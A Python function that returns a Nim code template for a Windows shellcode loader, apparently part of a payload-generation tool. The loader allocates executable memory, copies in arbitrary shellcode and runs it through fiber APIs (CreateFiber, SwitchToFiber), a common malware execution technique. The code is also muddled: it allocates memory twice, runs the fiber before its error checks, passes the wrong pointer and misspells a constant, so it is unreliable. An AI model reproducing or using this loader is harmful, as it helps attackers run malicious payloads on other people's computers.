def fiber_func():
    return """
proc fiberTrampoline(param: pointer) {.stdcall.} =
  let sc = cast[proc () {.cdecl.}](param)
  sc()


proc fiber_execute_shellcode(shellcode: openArray[byte]) =
  let mem = VirtualAlloc(nil, shellcode.len, MEM_COMMIT, PAGE_EXECUTE_READWRITE)
  let MasterFiber = ConvertThreadToFiber(NULL)
  let vAlloc = VirtualAlloc(NULL, cast[SIZE_T](shellcode.len), MEM_COMMIT, PAGE_EXECUTE_READ_WRITE)
  var bytesWritten: SIZE_T
  let pHandle = GetCurrentProcess()
  WriteProcessMemory( pHandle, vAlloc, unsafeaddr shellcode, cast[SIZE_T](shellcode.len), addr bytesWritten)
  let xFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](vAlloc), NULL)
  SwitchToFiber(xFiber)


  if mem == nil:
    echo "no allocated memory"
    return

  copyMem(mem, shellcode[0].addr, shellcode.len)


  let memFiber = ConvertThreadToFiber(nil)
  if memFiber == nil:
    echo "error when converting thread to fiber"
    discard VirtualFree(mem, 0, MEM_RELEASE)
    return


  let newFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](fiberTrampoline), mem)
  if newFiber == nil:
    echo "error when creating fiber"
    discard ConvertFiberToThread()
    discard VirtualFree(mem, 0, MEM_RELEASE)
    return

  SwitchToFiber(newFiber)

 
"""